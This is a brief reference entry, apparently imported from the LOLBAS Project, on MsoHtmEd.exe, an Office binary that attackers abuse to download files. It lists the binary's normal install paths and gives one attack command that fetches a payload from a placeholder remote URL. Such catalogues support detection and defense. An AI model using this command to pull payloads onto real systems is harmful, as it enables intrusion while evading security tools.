---
title: "MsoHtmEd.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download]
---
# MsoHtmEd.exe

Microsoft Office component

## How attackers use it
- **Download** (T1105): Downloads payload from remote server
  `MsoHtmEd.exe {REMOTEURL}`

## Normal locations
- `C:\Program Files (x86)\Microsoft Office 16\ClientX86\Root\Office16\MSOHTMED.exe`
- `C:\Program Files\Microsoft Office 16\ClientX64\Root\Office16\MSOHTMED.exe`
- `C:\Program Files (x86)\Microsoft Office\Office16\MSOHTMED.exe`
- `C:\Program Files\Microsoft Office\Office16\MSOHTMED.exe`
- `C:\Program Files (x86)\Microsoft Office 15\ClientX86\Root\Office15\MSOHTMED.exe`
- `C:\Program Files\Microsoft Office 15\ClientX64\Root\Office15\MSOHTMED.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
